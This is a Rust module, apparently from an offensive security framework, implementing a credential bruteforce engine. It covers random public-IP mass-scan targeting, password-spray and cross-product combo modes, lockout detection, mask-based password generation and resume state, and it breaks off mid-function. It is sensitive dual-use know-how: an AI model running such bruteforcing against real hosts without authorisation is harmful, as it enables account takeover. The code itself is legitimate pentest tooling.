use anyhow::{Context, Result, anyhow};
use colored::*;
use futures::stream::{FuturesUnordered, StreamExt};
use rand::RngExt;
use std::collections::HashMap;
use std::future::Future;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::time::{Duration, Instant};
use tokio::fs::OpenOptions;
use tokio::io::AsyncWriteExt;
use tokio::sync::{Mutex, Semaphore, mpsc};
use tokio::task::JoinSet;

/// Standard IP exclusion ranges for mass scanning (private, reserved, CDN, DNS).
pub const EXCLUDED_RANGES: &[&str] = &[
    "10.0.0.0/8",
    "127.0.0.0/8",
    "172.16.0.0/12",
    "192.168.0.0/16",
    "224.0.0.0/4",
    "240.0.0.0/4",
    "0.0.0.0/8",
    "100.64.0.0/10",
    "169.254.0.0/16",
    "255.255.255.255/32",
    // Cloudflare
    "103.21.244.0/22",
    "103.22.200.0/22",
    "103.31.4.0/22",
    "104.16.0.0/13",
    "104.24.0.0/14",
    "108.162.192.0/18",
    "131.0.72.0/22",
    "141.101.64.0/18",
    "162.158.0.0/15",
    "172.64.0.0/13",
    "173.245.48.0/20",
    "188.114.96.0/20",
    "190.93.240.0/20",
    "197.234.240.0/22",
    "198.41.128.0/17",
    "1.1.1.1/32",
    "1.0.0.1/32",
    // Google
    "8.8.8.8/32",
    "8.8.4.4/32",
];

/// Standard statistics tracking for bruteforce modules.
/// Provides real-time progress with ETA, percentage, speed, and lockout detection.
pub struct BruteforceStats {
    total_attempts: AtomicU64,
    successful_attempts: AtomicU64,
    failed_attempts: AtomicU64,
    error_attempts: AtomicU64,
    retried_attempts: AtomicU64,
    total_expected: AtomicU64,
    consecutive_errors: AtomicU64,
    start_time: Instant,
    unique_errors: Mutex<HashMap<String, usize>>,
}

impl BruteforceStats {
    pub fn new() -> Self {
        Self {
            total_attempts: AtomicU64::new(0),
            successful_attempts: AtomicU64::new(0),
            failed_attempts: AtomicU64::new(0),
            error_attempts: AtomicU64::new(0),
            retried_attempts: AtomicU64::new(0),
            total_expected: AtomicU64::new(0),
            consecutive_errors: AtomicU64::new(0),
            start_time: Instant::now(),
            unique_errors: Mutex::new(HashMap::new()),
        }
    }

    /// Set the total expected number of attempts (enables percentage + ETA display).
    pub fn set_total(&self, n: u64) {
        self.total_expected.store(n, Ordering::Relaxed);
    }

    pub fn record_attempt(&self, success: bool, error: bool) {
        self.total_attempts.fetch_add(1, Ordering::Relaxed);
        if error {
            self.error_attempts.fetch_add(1, Ordering::Relaxed);
            self.consecutive_errors.fetch_add(1, Ordering::Relaxed);
        } else if success {
            self.successful_attempts.fetch_add(1, Ordering::Relaxed);
            self.consecutive_errors.store(0, Ordering::Relaxed);
        } else {
            self.failed_attempts.fetch_add(1, Ordering::Relaxed);
            self.consecutive_errors.store(0, Ordering::Relaxed);
        }
    }

    pub fn record_success(&self) {
        self.record_attempt(true, false);
    }

    pub fn record_failure(&self) {
        self.record_attempt(false, false);
    }

    pub fn record_retry(&self) {
        self.retried_attempts.fetch_add(1, Ordering::Relaxed);
    }

    /// Returns true if consecutive errors exceed the threshold (possible lockout).
    pub fn is_lockout_likely(&self, threshold: u64) -> bool {
        self.consecutive_errors.load(Ordering::Relaxed) >= threshold
    }

    pub async fn record_error_detail(&self, msg: String) {
        let mut guard = self.unique_errors.lock().await;
        *guard.entry(msg).or_insert(0) += 1;
    }

    pub async fn record_error(&self, msg: String) {
        self.record_attempt(false, true);
        self.record_error_detail(msg).await;
    }

    pub fn print_progress(&self) {
        let total = self.total_attempts.load(Ordering::Acquire);
        let success = self.successful_attempts.load(Ordering::Acquire);
        let errors = self.error_attempts.load(Ordering::Acquire);
        let retries = self.retried_attempts.load(Ordering::Acquire);
        let expected = self.total_expected.load(Ordering::Acquire);
        let elapsed_d = self.start_time.elapsed();
        let rate = crate::utils::stats::rate_per_sec(total, elapsed_d);

        if expected > 0 {
            let pct = crate::utils::stats::percent(total, expected);
            let eta_str = crate::utils::stats::format_duration(
                crate::utils::stats::eta(total, expected, elapsed_d).as_secs_f64(),
            );

            crate::mprint!(
                "\r{} {}/{} ({:.1}%) | {} OK | {} err | {} retry | {:.1}/s | ETA: {}    ",
                "[Progress]".cyan(),
                total.to_string().bold(),
                expected,
                pct,
                success.to_string().green(),
                errors.to_string().red(),
                retries,
                rate,
                eta_str.yellow()
            );
        } else {
            crate::mprint!(
                "\r{} {} attempts | {} OK | {} err | {} retry | {:.1}/s    ",
                "[Progress]".cyan(),
                total.to_string().bold(),
                success.to_string().green(),
                errors.to_string().red(),
                retries,
                rate
            );
        }
        if let Err(e) = std::io::Write::flush(&mut std::io::stdout()) {
            crate::meprintln!("[!] Flush failed: {}", e);
        }
    }

    pub async fn print_final(&self) {
        crate::mprintln!();
        let total = self.total_attempts.load(Ordering::Acquire);
        let success = self.successful_attempts.load(Ordering::Acquire);
        let failed = self.failed_attempts.load(Ordering::Acquire);
        let errors = self.error_attempts.load(Ordering::Acquire);
        let retries = self.retried_attempts.load(Ordering::Acquire);
        let expected = self.total_expected.load(Ordering::Acquire);
        let elapsed = self.start_time.elapsed().as_secs_f64();
        let elapsed_str = crate::utils::stats::format_duration(elapsed);

        crate::mprintln!("{}", "=== Final Statistics ===".bold());
        if expected > 0 {
            crate::mprintln!(
                "  Total attempts:    {}/{} ({:.1}%)",
                total,
                expected,
                crate::utils::stats::percent(total, expected)
            );
        } else {
            crate::mprintln!("  Total attempts:    {}", total);
        }
        crate::mprintln!(
            "  Successful:        {}",
            success.to_string().green().bold()
        );
        crate::mprintln!("  Failed:            {}", failed);
        crate::mprintln!("  Errors:            {}", errors.to_string().red());
        crate::mprintln!("  Retries:           {}", retries);
        crate::mprintln!("  Elapsed time:      {}", elapsed_str);
        if elapsed > 0.0 {
            crate::mprintln!(
                "  Average rate:      {:.1} attempts/s",
                crate::utils::stats::rate_per_sec(total, self.start_time.elapsed())
            );
        }

        let errors_guard = self.unique_errors.lock().await;
        if !errors_guard.is_empty() {
            crate::mprintln!("\n{}", "Top Errors:".bold());
            let mut sorted_errors: Vec<_> = errors_guard.iter().collect();
            sorted_errors.sort_by(|a, b| b.1.cmp(a.1));
            for (msg, count) in sorted_errors.into_iter().take(5) {
                crate::mprintln!("  - {}: {}", msg.yellow(), count);
            }
        }
    }
}

/// Format seconds into HH:MM:SS display string.
/// Compute exponential backoff delay with random jitter.
/// `base_ms` — base delay in milliseconds (e.g. 500)
/// `attempt` — retry attempt number (0-indexed, delay doubles each time)
/// `max_multiplier` — cap on the 2^attempt multiplier (e.g. 8 = max 8x base)
pub fn backoff_delay(base_ms: u64, attempt: u32, max_multiplier: u64) -> Duration {
    let multiplier = (1u64 << attempt.min(16)).min(max_multiplier);
    let backoff = base_ms.saturating_mul(multiplier);
    let jitter = if backoff > 0 {
        rand::rng().random_range(0..=backoff / 2)
    } else {
        0
    };
    Duration::from_millis(backoff.saturating_add(jitter))
}

pub fn generate_random_public_ip(exclusions: &[ipnetwork::IpNetwork]) -> Option<IpAddr> {
    let mut rng = rand::rng();
    const MAX_ATTEMPTS: u32 = 500_000;
    for _ in 0..MAX_ATTEMPTS {
        let first = rng.random_range(1u8..224);
        if first == 10 || first == 127 {
            continue;
        }
        let ip = IpAddr::V4(Ipv4Addr::new(
            first,
            rng.random_range(0..=255),
            rng.random_range(0..=255),
            rng.random_range(1..=254),
        ));

        if !exclusions.iter().any(|net| net.contains(ip)) {
            return Some(ip);
        }
    }
    // Exhausted attempts — the exclusion set may simply be very broad. Try a
    // wider deterministic sweep before giving up: a random walk spends most of
    // its budget re-drawing excluded space when a single /8 dominates the
    // exclusions.
    tracing::warn!(
        "generate_random_public_ip: exhausted {} random attempts; falling back to a deterministic sweep",
        MAX_ATTEMPTS
    );
    // Sweep one representative address per non-special /8, with several
    // offsets per block so a narrow exclusion (a /24, a /32) inside an
    // otherwise free /8 doesn't kill the whole block.
    for first in 1u8..=223u8 {
        if first == 10 || first == 127 {
            continue;
        }
        for (second, third, fourth) in [
            (0u8, 0u8, 1u8),
            (0, 0, 2),
            (1, 0, 1),
            (0, 1, 1),
            (12, 34, 56),
            (200, 100, 50),
        ] {
            let ip = IpAddr::V4(Ipv4Addr::new(first, second, third, fourth));
            if !exclusions.iter().any(|net| net.contains(ip)) {
                return Some(ip);
            }
        }
    }
    // Every public candidate is excluded — the operator has excluded the entire
    // routable IPv4 space, so no address can be returned safely. Returning
    // ANY address here (including a documented "sentinel") would hand back an
    // address the operator excluded — the exact bug this fixes — because a
    // /0 exclusion contains every address, sentinels included. Fail loudly
    // and return `None`; callers must skip this probe.
    crate::meprintln!(
        "{}",
        "[!] Every candidate public IP is excluded — nothing left to scan (no address available)"
            .red()
            .bold()
    );
    None
}

/// Process-wide cache of the "already checked" IP set. Loading the file once
/// per state file (instead of re-reading the whole thing for every IP) turns the
/// resume scan from O(n²) into O(n).
///
/// 4.24: the cache used to be keyed by the bare file NAME and live for the
/// whole process, unbounded. Two problems: (a) a long-lived API daemon sweeping
/// many different state files pinned every set in memory forever, and (b) a
/// state file that was rewritten/truncated between runs (or two runs sharing a
/// name) silently kept the first run's set — a changed file invalidated
/// nothing, so a fresh scan resumed from a stale checkpoint and skipped hosts
/// it had never actually probed. The key now includes the file's (mtime, len)
/// so any change to the file reloads it, and the number of cached sets is
/// capped.
///
/// The cached set reflects the on-disk resume state captured the first time the
/// file is consulted for that (name, stat); IPs marked *during* the run aren't
/// re-queried because each address appears exactly once in `network.iter()`.
type CheckedSet = Arc<std::sync::Mutex<std::collections::HashSet<String>>>;

/// Cache identity: the validated state-file NAME plus the stat of the file we
/// actually loaded. A different mtime or length means the file changed under
/// us, so the old set must not be reused.
#[derive(Clone, PartialEq, Eq, Hash)]
struct CheckedSetKey {
    name: String,
    mtime: Option<std::time::SystemTime>,
    len: u64,
}

/// Cap on cached state files (each holds a potentially large `HashSet`).
const MAX_CHECKED_CACHE_ENTRIES: usize = 32;

/// Cap on IPs loaded from one state file, so a runaway/corrupt file can't OOM
/// the process even under the byte cap below.
const MAX_CHECKED_IPS_PER_FILE: usize = 2_000_000;

/// Cap state-file size to keep a corrupted/runaway file from OOMing us.
const MAX_STATE_FILE: u64 = 256 * 1024 * 1024;

type CheckedCache = HashMap<CheckedSetKey, CheckedSet>;
static CHECKED_IP_CACHE: once_cell::sync::Lazy<std::sync::Mutex<CheckedCache>> =
    once_cell::sync::Lazy::new(|| std::sync::Mutex::new(CheckedCache::new()));

/// Load (and cache) the set of IPs recorded in `state_file`. Each line is of
/// the form `checked: <ip>`; we store the `<ip>` token so lookups are exact
/// full-token matches rather than substring scans. The file is parsed once per
/// state file+stat and the resulting set is reused for every subsequent IP,
/// turning the resume scan from O(n²) (one full re-read per IP) into O(n).
async fn checked_set_for(state_file: &str) -> CheckedSet {
    // Current identity of the file on disk (name + what we would read now).
    let (key_mtime, key_len) = match tokio::fs::metadata(state_file).await {
        Ok(meta) => (meta.modified().ok(), meta.len()),
        Err(_) => (None, 0),
    };
    let key = CheckedSetKey {
        name: state_file.to_string(),
        mtime: key_mtime,
        len: key_len,
    };
    {
        let cache = CHECKED_IP_CACHE.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(set) = cache.get(&key) {
            return set.clone();
        }
    }

    let mut set = std::collections::HashSet::new();
    match tokio::fs::metadata(state_file).await {
        Ok(meta) if meta.len() > MAX_STATE_FILE => {
            crate::meprintln!(
                "[!] State file '{state_file}' exceeds the size cap; treating it as empty"
            );
        }
        Ok(_) => match tokio::fs::read_to_string(state_file).await {
            Ok(contents) => {
                for line in contents.lines() {
                    // Match the exact on-disk format `checked: <ip>` and pull
                    // out the full IP token (no substring matching, so
                    // `1.2.3.4` never matches `1.2.3.40` / `11.2.3.4`).
                    if let Some(ip) = line.strip_prefix("checked: ") {
                        let ip = ip.trim();
                        if !ip.is_empty() {
                            if set.len() >= MAX_CHECKED_IPS_PER_FILE {
                                crate::meprintln!(
                                    "[!] State file '{state_file}' holds more than {MAX_CHECKED_IPS_PER_FILE} entries; ignoring the rest"
                                );
                                break;
                            }
                            set.insert(ip.to_string());
                        }
                    }
                }
            }
            Err(e) => {
                tracing::debug!("failed to read state file {state_file}: {e}");
            }
        },
        Err(e) => tracing::trace!("state file {state_file} not accessible: {e}"),
    }

    let set: CheckedSet = Arc::new(std::sync::Mutex::new(set));
    let mut cache = CHECKED_IP_CACHE.lock().unwrap_or_else(|e| e.into_inner());
    // Bound the number of cached sets; evict an arbitrary (randomised-order)
    // entry when full. A cache miss only costs a re-read.
    while cache.len() >= MAX_CHECKED_CACHE_ENTRIES {
        let victim = cache.keys().next().cloned();
        match victim {
            Some(k) => {
                cache.remove(&k);
            }
            None => break,
        }
    }
    cache
        .entry(key)
        .or_insert_with(|| set.clone())
        .clone()
}

/// Insert `ip` into every cached set for `state_file`.
///
/// The key includes the file stat, but an append changes the mtime/length — so
/// matching by key here would miss the entry the run is actually consulting and
/// leave `is_ip_checked` disagreeing with disk. Match by the validated file
/// NAME instead (the cache is bounded, so this is cheap) and update whatever
/// set this run loaded.
fn remember_checked_ip(state_file: &str, ip: &str) {
    let cache = CHECKED_IP_CACHE.lock().unwrap_or_else(|e| e.into_inner());
    for (key, set) in cache.iter() {
        if key.name == state_file {
            set.lock().unwrap_or_else(|e| e.into_inner())
                .insert(ip.to_string());
        }
    }
}

/// A resume state file is an in-memory-checkpoint *name*, never a path: it
/// must not escape the working directory, traverse, or name a device/FIFO.
///
/// This validation used to live (duplicated, and inconsistently) inside
/// `is_ip_checked` / `mark_ip_checked`: `is_ip_checked` answered `false`
/// ("not yet checked") for exactly the names `mark_ip_checked` refused to
/// write, so a bad name silently disabled resume with no diagnostic. The
/// check now runs ONCE, up front in `run_subnet_bruteforce`, and a bad name
/// fails the scan loudly instead of degrading silently.
pub fn validate_state_file_name(state_file: &str) -> Result<()> {
    if state_file.is_empty() {
        return Err(anyhow!("state file name must not be empty"));
    }
    if state_file.contains('\0') {
        return Err(anyhow!("state file '{state_file}' contains a NUL byte"));
    }
    if state_file.contains('/') || state_file.contains('\\') {
        return Err(anyhow!(
            "state file '{state_file}' must be a bare file name — no directories allowed"
        ));
    }
    if std::path::Path::new(state_file).is_absolute() {
        return Err(anyhow!(
            "state file '{state_file}' must not be an absolute path"
        ));
    }
    if state_file.contains("..") {
        return Err(anyhow!("state file '{state_file}' must not contain '..'"));
    }
    Ok(())
}

pub async fn is_ip_checked(ip: &impl ToString, state_file: &str) -> Result<bool> {
    validate_state_file_name(state_file)?;
    let set = checked_set_for(state_file).await;
    let guard = set.lock().unwrap_or_else(|e| e.into_inner());
    Ok(guard.contains(&ip.to_string()))
}

pub async fn mark_ip_checked(ip: &impl ToString, state_file: &str) {
    if let Err(e) = validate_state_file_name(state_file) {
        crate::meprintln!("[!] {e:#}");
        return;
    }
    let ip_str = ip.to_string();
    let data = format!("checked: {}\n", ip_str);
    // O_NOFOLLOW: lexical validation (above) cannot stop a SYMLINK planted at
    // the state-file path — the append would then write through it into a file
    // of the planter's choosing. Refuse instead.
    // tokio's OpenOptions has no `custom_flags` (no unix ext in this build),
    // so the symlink refusal is done with `symlink_metadata` BEFORE opening:
    // a pre-planted state-file symlink is refused outright.
    #[cfg(unix)]
    if let Ok(meta) = std::fs::symlink_metadata(state_file)
        && meta.file_type().is_symlink()
    {
        crate::meprintln!(
            "[!] State file '{}' is a symlink — refusing to follow (resume state would be redirected)",
            state_file
        );
        return;
    }
    let mut open_opts = OpenOptions::new();
    open_opts.create(true).append(true);
    match open_opts.open(state_file).await {
        Ok(mut file) => {
            if let Err(e) = file.write_all(data.as_bytes()).await {
                crate::meprintln!("[!] Write failed: {e:#}");
            } else {
                // Keep the in-memory checked-set cache consistent with the
                // append so a later `is_ip_checked` for the same file/IP agrees
                // with disk without re-reading. (The append changed the file's
                // stat, so the key-based lookup would miss — match by name.)
                remember_checked_ip(state_file, &ip_str);
            }
        }
        Err(e) => {
            crate::meprintln!("[!] Could not open state file '{}': {e:#}", state_file);
        }
    }
}

/// Check if a target string is a CIDR subnet (e.g. "192.168.8.0/21").
/// Any valid CIDR notation (including 0.0.0.0/0) is treated as a subnet target.
pub fn is_subnet_target(target: &str) -> bool {
    if !target.contains('/') {
        return false;
    }
    target.parse::<ipnetwork::IpNetwork>().is_ok()
}

/// Parse a CIDR string into an IpNetwork for lazy iteration.
/// Does NOT allocate a Vec — callers iterate with `network.iter()`.
/// This handles ANY subnet size (/0 through /32) without OOM risk.
pub fn parse_subnet(target: &str) -> Result<ipnetwork::IpNetwork, anyhow::Error> {
    let network: ipnetwork::IpNetwork = target
        .parse()
        .map_err(|e| anyhow::anyhow!("Invalid CIDR '{}': {}", target, e))?;
    Ok(network)
}

/// Get the number of host IPs in a network (for display purposes).
pub fn subnet_host_count(net: &ipnetwork::IpNetwork) -> u128 {
    match net.size() {
        ipnetwork::NetworkSize::V4(n) => n as u128,
        ipnetwork::NetworkSize::V6(n) => n,
    }
}

/// Host cap applied by `run_subnet_bruteforce`.
///
/// The subnet iterator is lazy, so nothing else bounds how many hosts a
/// single call walks: an IPv6 `/1` would enumerate 2^127 addresses. The cap
/// is an operator setting (`setg bruteforce_host_cap`) clamped to a sane
/// range, so an explicit opt-in can raise it but nobody can accidentally set
/// it to "unbounded".
fn subnet_host_cap() -> u128 {
    const DEFAULT_CAP: u128 = 1_000_000;
    const MAX_CAP: u128 = 100_000_000;
    match crate::tenant::resolve()
        .global_options()
        .try_get("bruteforce_host_cap")
    {
        Some(v) => match v.trim().parse::<u128>() {
            Ok(n) if n > 0 => n.min(MAX_CAP),
            Ok(_) => {
                tracing::debug!("bruteforce_host_cap <= 0 is meaningless; using the default cap");
                DEFAULT_CAP
            }
            Err(e) => {
                tracing::debug!("invalid bruteforce_host_cap '{v}': {e}; using the default cap");
                DEFAULT_CAP
            }
        },
        None => DEFAULT_CAP,
    }
}

// ============================================================
// UNIFIED MASS SCAN ENGINE
// ============================================================

/// Check if a target triggers mass scan mode.
/// Recognizes: "random", "0.0.0.0/0", bare "0.0.0.0", CIDR subnets, and file
/// paths. Bare "0.0.0.0" is an operator alias for the full-internet sweep
/// (2026-06-09, reversing the earlier M45 single-host rule); the scheduler
/// still gates the actual sweep behind an advisory + confirmation.
pub fn is_mass_scan_target(target: &str) -> bool {
    let lower = target.trim().to_ascii_lowercase();
    target == "random"
        || target == "0.0.0.0/0"
        || target == "0.0.0.0"
        || lower == "seq"
        || lower == "sequential"
        || lower.starts_with("seq:")
        || lower.starts_with("sequential:")
        || is_subnet_target(target)
        || std::path::Path::new(target).is_file()
}

// MassScanConfig and run_mass_scan removed in v0.5.1 — universal mass-scan
// fan-out is now handled by `crate::scheduler::run` for every module.
// See docs/Legacy.md for migration history.

// ============================================================
// GENERIC BRUTEFORCE ENGINE
// ============================================================

/// Result of a single login attempt.
#[derive(Debug)]
pub enum LoginResult {
    /// Authentication succeeded.
    Success,
    /// Authentication was explicitly rejected. Do not retry.
    AuthFailed,
    /// Connection/protocol error occurred.
    Error { message: String, retryable: bool },
}

/// Credential combination strategy.
#[derive(Clone, Copy, Debug)]
pub enum ComboMode {
    /// Pair user\[i\] with pass\[i\], cycling the shorter list.
    Linear,
    /// Full cross product: every user × every password.
    Combo,
    /// Password spray: for each password, try all users (avoids account lockout).
    Spray,
}

/// Hard cap on materialized combos. Beyond this, callers should route through
/// `run_bruteforce_streaming` so we don't OOM on a 10⁷×10⁵ wordlist combo.
const MAX_COMBOS: usize = 10_000_000;

/// Number of 10-consecutive-error lockout pauses tolerated (with no success)
/// before the engine gives up on a host instead of pausing-and-grinding forever.
const MAX_LOCKOUT_PAUSES: u64 = 3;

/// When to stop a host's bruteforce on a successful login. Controlled by
/// `setg cred_stop_mode` (host | user | all); defaults from `stop_on_success`.
#[derive(Clone, Copy, PartialEq)]
enum StopMode {
    /// Stop the whole host after the first valid credential (hydra `-f` / the
    /// historical default).
    Host,
    /// Stop trying a username once ITS password is found, but keep going for
    /// other usernames (medusa default).
    User,
    /// Never stop on success — find every valid credential (hydra default).
    All,
}

/// Resolve the stop mode from `setg cred_stop_mode`, falling back to the config's
/// `stop_on_success` (true => Host, false => All) when unset/unknown.
fn resolve_stop_mode(default_stop_on_success: bool) -> StopMode {
    let fallback = if default_stop_on_success {
        StopMode::Host
    } else {
        StopMode::All
    };
    match crate::tenant::resolve()
        .global_options()
        .try_get("cred_stop_mode")
    {
        Some(v) => match v.trim().to_lowercase().as_str() {
            "host" | "first" => StopMode::Host,
            "user" | "peruser" | "per_user" => StopMode::User,
            "all" | "findall" | "find_all" | "none" => StopMode::All,
            other => {
                tracing::debug!("unknown cred_stop_mode '{other}'; using default");
                fallback
            }
        },
        None => fallback,
    }
}

/// Generate credential pairs with full combo mode control.
/// - Linear: pairs user\[i\] with pass\[i\], cycling the shorter list.
/// - Combo: full cross product (user × pass).
/// - Spray: for each password, try all users (lockout-safe ordering).
///
/// Output is hard-capped at `MAX_COMBOS` entries; if the requested combo count
/// exceeds the cap, a warning is printed and the remainder is dropped.
pub fn generate_combos_mode(
    usernames: &[String],
    passwords: &[String],
    mode: ComboMode,
) -> Vec<(String, String)> {
    if usernames.is_empty() || passwords.is_empty() {
        return Vec::new();
    }
    let requested = match mode {
        ComboMode::Combo | ComboMode::Spray => usernames.len().saturating_mul(passwords.len()),
        ComboMode::Linear => std::cmp::max(usernames.len(), passwords.len()),
    };
    let cap = requested.min(MAX_COMBOS);
    if requested > MAX_COMBOS {
        crate::meprintln!(
            "{}",
            format!(
                "[!] Combo cap reached: requested {} pairs, truncated to {}. Use streaming mode for large wordlists.",
                requested, MAX_COMBOS
            ).yellow()
        );
    }
    let mut combos = Vec::with_capacity(cap);
    match mode {
        ComboMode::Combo => {
            'outer: for u in usernames {
                for p in passwords {
                    if combos.len() >= cap {
                        break 'outer;
                    }
                    combos.push((u.clone(), p.clone()));
                }
            }
        }
        ComboMode::Spray => {
            'outer: for p in passwords {
                for u in usernames {
                    if combos.len() >= cap {
                        break 'outer;
                    }
                    combos.push((u.clone(), p.clone()));
                }
            }
        }
        ComboMode::Linear => {
            for i in 0..cap {
                let u = &usernames[i % usernames.len()];
                let p = &passwords[i % passwords.len()];
                combos.push((u.clone(), p.clone()));
            }
        }
    }
    combos
}

/// Load user:pass credential pairs from a file (one pair per line, colon-separated).
/// Uses streaming for large files to avoid OOM with huge credential lists.
pub fn load_credential_file(path: &str) -> Result<Vec<(String, String)>> {
    let mut combos = Vec::new();
    if crate::utils::wordlist::should_stream(path) {
        // The "streaming" branch still accumulates every parsed pair into a
        // single in-memory Vec, so a multi-GB credential file would OOM the
        // process. Enforce a hard entry cap: once we hit MAX_COMBOS, stop
        // accumulating and warn, mirroring generate_combos_mode's behaviour.
        let mut capped = false;
        crate::utils::load_lines_batched(
            path,
            crate::utils::wordlist::DEFAULT_BATCH_SIZE,
            |batch| {
                if capped {
                    return;
                }
                for line in batch {
                    if combos.len() >= MAX_COMBOS {
                        capped = true;
                        break;
                    }
                    if let Some((user, pass)) = line.split_once(':') {
                        combos.push((user.to_string(), pass.to_string()));
                    }
                }
            },
        )?;
        if capped {
            crate::meprintln!(
                "{}",
                format!(
                    "[!] Credential file cap reached: truncated to {} pairs. Split the file or use a smaller list.",
                    MAX_COMBOS
                )
                .yellow()
            );
        }
    } else {
        let lines = crate::utils::load_lines(path)?;
        for line in lines {
            if let Some((user, pass)) = line.split_once(':') {
                combos.push((user.to_string(), pass.to_string()));
            }
        }
    }
    Ok(combos)
}

/// Generate brute-force candidate passwords from a hydra `-x`-style mask spec
/// `MIN:MAX:CHARSET`. CHARSET placeholders mirror hydra: `a` → a-z, `A` → A-Z,
/// `1` → 0-9; any other character is taken literally (and added to the set).
/// Every string of length `MIN..=MAX` over the (deduplicated) charset is
/// enumerated with an odometer counter. Output is hard-capped at `MAX_COMBOS`
/// with a warning so a wide mask can't OOM the process.
///
/// Examples: `1:4:a1` = 1–4 chars of [a-z0-9]; `6:8:A1!@#` = 6–8 chars of
/// [A-Z0-9] plus the literals `!`, `@`, `#`.
pub fn generate_mask_passwords(spec: &str) -> Result<Vec<String>> {
    let mut it = spec.splitn(3, ':');
    let (min_s, max_s, charset_s) = match (it.next(), it.next(), it.next()) {
        (Some(a), Some(b), Some(c)) => (a, b, c),
        _ => anyhow::bail!("bruteforce_mask must be MIN:MAX:CHARSET (e.g. 1:4:a1); got '{spec}'"),
    };
    let min: usize = min_s
        .trim()
        .parse()
        .with_context(|| format!("mask MIN '{min_s}' is not a number"))?;
    let max: usize = max_s
        .trim()
        .parse()
        .with_context(|| format!("mask MAX '{max_s}' is not a number"))?;
    if min == 0 || max == 0 {
        anyhow::bail!("mask MIN/MAX must be >= 1 (got {min}:{max})");
    }
    if min > max {
        anyhow::bail!("mask MIN ({min}) is greater than MAX ({max})");
    }
    if max > 32 {
        anyhow::bail!("mask MAX ({max}) too large (>32) — refusing to enumerate");
    }

    // Expand the charset placeholders into concrete characters, deduplicating
    // while preserving the operator's ordering.
    let mut charset: Vec<char> = Vec::new();
    let mut seen = std::collections::HashSet::new();
    for c in charset_s.chars() {
        match c {
            'a' => {
                for ch in b'a'..=b'z' {
                    let ch = ch as char;
                    if seen.insert(ch) {
                        charset.push(ch);
                    }
                }
            }
            'A' => {
                for ch in b'A'..=b'Z' {
                    let ch = ch as char;
                    if seen.insert(ch) {
                        charset.push(ch);
                    }
                }
            }
            '1' => {
                for ch in b'0'..=b'9' {
                    let ch = ch as char;
                    if seen.insert(ch) {
                        charset.push(ch);
                    }
                }
            }
            other => {
                if seen.insert(other) {
                    charset.push(other);
                }
            }
        }
    }
    if charset.is_empty() {
        anyhow::bail!("mask CHARSET '{charset_s}' expanded to nothing");
    }

    let mut out: Vec<String> = Vec::new();
    let mut capped = false;
    'lengths: for len in min..=max {
        // Odometer over `len` positions, each indexing into `charset`. Start at
        // all-zero and increment the least-significant position with carry.
        let mut idx = vec![0usize; len];
        loop {
            if out.len() >= MAX_COMBOS {
                capped = true;
                break 'lengths;
            }
            out.push(idx.iter().map(|&i| charset[i]).collect());
            // Increment the odometer; `carry` stays true while a position wraps.
            let mut carry = true;
            let mut pos = len;
            while carry && pos > 0 {
                pos -= 1;
                idx[pos] += 1;
                if idx[pos] == charset.len() {
                    idx[pos] = 0;
                } else {
                    carry = false;
                }
            }
            // A carry that survives past position 0 means this length is done.
            if carry {
                break;
            }
        }
    }
    if capped {
        crate::meprintln!(
            "{}",
            format!(
                "[!] Mask cap reached: truncated to {} candidates. Narrow the charset or length range.",
                MAX_COMBOS
            )
            .yellow()
        );
    }
    Ok(out)
}

/// Whether streaming-bruteforce batch resume is enabled (`setg bruteforce_resume y`).
fn bruteforce_resume_enabled() -> bool {
    match crate::tenant::resolve()
        .global_options()
        .try_get("bruteforce_resume")
    {
        Some(v) => matches!(
            v.trim().to_lowercase().as_str(),
            "y" | "yes" | "true" | "1" | "on"
        ),
        None => false,
    }
}

/// Stable per-run resume key: changing anything that would make a recorded
/// batch index meaningless must start a fresh run rather than resuming a stale
/// one.
///
/// 4.27: the key used to cover only target/port/wordlist-name/size/mode. Two
/// runs that differed in the USERNAME list, the service name, the retry/timeout
/// policy, or which batches the driver had already consumed produced the SAME
/// key, so run B resumed at run A's batch index — silently skipping every
/// credential run A had covered, with different usernames. Every input that
/// changes what a batch index means is hashed into the key now.
/// Lowercase hex encoding of a digest. The digest crates return a
/// `GenericArray`, which does not implement `LowerHex` (formatting one with
/// `{:x}` does not compile) — a manual encoder keeps the resume key stable
/// across digest-crate versions.
fn hex_digest(digest: &[u8]) -> String {
    let mut out = String::with_capacity(digest.len() * 2);
    for b in digest {
        out.push(char::from_digit((b >> 4) as u32, 16).unwrap_or('0'));
        out.push(char::from_digit((b & 0x0f) as u32, 16).unwrap_or('0'));
    }
    out
}

fn bruteforce_resume_key(
    target: &str,
    port: u16,
    pass_path: &str,
    mode: ComboMode,
    usernames: &[String],
    config: &BruteforceConfig,
) -> String {
    use sha2::{Digest, Sha256};
    let mut hasher = Sha256::new();
    let fname = match std::path::Path::new(pass_path)
        .file_name()
        .and_then(|s| s.to_str())
    {
        Some(f) => f,
        None => pass_path,
    };
    // Structural fields.
    for part in [
        fname.as_bytes(),
        b"|",
        target.as_bytes(),
        b"|",
        port.to_string().as_bytes(),
        b"|",
        pass_path.as_bytes(),
        b"|",
        format!("{mode:?}").as_bytes(),
    ] {
        hasher.update(part);
    }
    // The credentials themselves: a different username list means the same
    // batch index points at completely different attempts.
    for u in usernames {
        hasher.update(u.as_bytes());
        hasher.update(b"\x1f");
    }
    // Run policy — a different retry/delay/concurrency policy changes how many
    // attempts a "completed" batch actually performed.
    for part in [
        config.service_name.as_bytes(),
        b"|",
        config.source_module.as_bytes(),
        b"|",
        config.max_retries.to_string().as_bytes(),
        b"|",
        config.delay_ms.to_string().as_bytes(),
        b"|",
        config.jitter_ms.to_string().as_bytes(),
        b"|",
        config.concurrency.to_string().as_bytes(),
    ] {
        hasher.update(part);
    }
    // And the wordlist CONTENT, not just its name+size (same-size different
    // bytes previously resolved to the same key). Stream the digest through a
    // buffered reader — hashing a multi-GB list must not slurp it into memory.
    let content = match std::fs::File::open(pass_path) {
        Ok(f) => {
            let mut reader = std::io::BufReader::with_capacity(256 * 1024, f);
            let mut file_hasher = Sha256::new();
            let mut total_seen: u64 = 0;
            let mut buf = vec![0u8; 256 * 1024];
            loop {
                match std::io::Read::read(&mut reader, &mut buf) {
                    Ok(0) => break,
                    Ok(n) => {
                        total_seen = total_seen.saturating_add(n as u64);
                        file_hasher.update(&buf[..n]);
                    }
                    // A read error is surfaced (weak key + loud log) rather than
                    // silently producing a key as if the file were intact.
                    Err(e) => {
                        tracing::warn!(
